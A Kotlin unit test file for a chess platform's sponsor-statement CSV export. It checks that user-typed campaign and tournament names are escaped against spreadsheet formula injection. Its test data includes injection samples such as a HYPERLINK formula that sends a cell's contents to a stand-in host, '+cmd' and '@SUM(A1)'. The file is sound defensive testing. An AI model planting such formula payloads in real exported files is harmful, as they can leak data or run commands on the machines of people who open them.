package com.playchess2earn.chess.sponsor

import com.playchess2earn.chess.sponsor.dto.SponsorStatementRowDto
import org.assertj.core.api.Assertions.assertThat
import org.junit.jupiter.api.Test
import java.math.BigDecimal
import java.time.Instant

/**
 * The statement export opened in a spreadsheet (EG-610).
 *
 * Campaign names are typed by any member who may spend, tournament names by
 * the organiser. A spreadsheet runs a cell that starts with `=`, `+`, `-` or
 * `@` — or a tab or carriage return before one — as a formula, quotes or
 * not, so a manager who named a campaign `=HYPERLINK(...)` handed the finance
 * member who opened the export a live link out of their own sheet. A text
 * field that starts like that is written with a `'` in front, inside its
 * quotes; what the system writes itself — the time, the signed amount — is
 * left as it is.
 */
class SponsorStatementCsvTest {
    @Test
    fun `a campaign or tournament name that a spreadsheet would run as a formula is written as text`() {
        val csv = SponsorStatementCsv.render(listOf(row(campaign = "=1+1", tournament = "@SUM(A1)")))

        assertThat(csv.split("\r\n")[1])
            .isEqualTo("2026-10-16T12:00:00Z,BOOST_PAID,-70.00,USD,12,\"'=1+1\",t1,\"'@SUM(A1)\",\"nordwingpay\",false")
    }

    @Test
    fun `every lead a spreadsheet reads as a formula is defused, and a quote inside is still doubled`() {
        val leads = listOf("+cmd", "-2+3", "\tTAB", "\rCR", "=HYPERLINK(\"https://x/?\"&A1,\"Open\")")

        val fields = leads.map { SponsorStatementCsv.render(listOf(row(campaign = it))).split("\r\n")[1].split(",", limit = 6)[5] }

        assertThat(fields[0]).startsWith("\"'+cmd\"")
        assertThat(fields[1]).startsWith("\"'-2+3\"")
        assertThat(fields[2]).startsWith("\"'\tTAB\"")
        assertThat(fields[3]).startsWith("\"'\rCR\"")
        assertThat(fields[4]).startsWith("\"'=HYPERLINK(\"\"https://x/?\"\"&A1")
    }

    @Test
    fun `an ordinary name and a negative amount are written exactly as before`() {
        val csv = SponsorStatementCsv.render(listOf(row(campaign = "Spring, Summer cup", tournament = "The \"Big\" Open")))

        assertThat(csv.split("\r\n")[1])
            .isEqualTo(
                "2026-10-16T12:00:00Z,BOOST_PAID,-70.00,USD,12,\"Spring, Summer cup\",t1,\"The \"\"Big\"\" Open\",\"nordwingpay\",false",
            )
    }

    @Test
    fun `the file opens with a byte order mark, so a spreadsheet on Windows reads the names as UTF-8`() {
        val csv = SponsorStatementCsv.render(listOf(row(campaign = "Kestrel Air — Flüge")))

        assertThat(csv).startsWith("\uFEFF" + SponsorStatementCsv.HEADER + "\r\n")
        assertThat(csv).contains("Kestrel Air — Flüge")
    }

    @Test
    fun `an export cut short at the ceiling says so on a line of its own, naming where it stops`() {
        val csv =
            SponsorStatementCsv.render(
                listOf(row(campaign = "Spring cup")),
                truncatedAt = Instant.parse("2026-01-02T03:04:05Z"),
            )

        val last = csv.split("\r\n").last { it.isNotEmpty() }

        assertThat(last).startsWith("\"#")
        assertThat(last).contains("1")
        assertThat(last).contains("2026-01-02T03:04:05Z")
    }

    @Test
    fun `an export that fits carries no such line, and the rows are all there is`() {
        val csv = SponsorStatementCsv.render(listOf(row(campaign = "Spring cup")))

        assertThat(csv.split("\r\n").filter { it.isNotEmpty() }).hasSize(2)
    }

    private fun row(
        campaign: String,
        tournament: String = "Weekly Arena",
    ) = SponsorStatementRowDto(
        id = 42L,
        at = Instant.parse("2026-10-16T12:00:00Z").toEpochMilli(),
        kind = "BOOST_PAID",
        amount = BigDecimal("-70.00"),
        campaignId = 12L,
        campaignName = campaign,
        tournamentId = "t1",
        tournamentName = tournament,
        payer = "nordwingpay",
        mixed = false,
    )
}
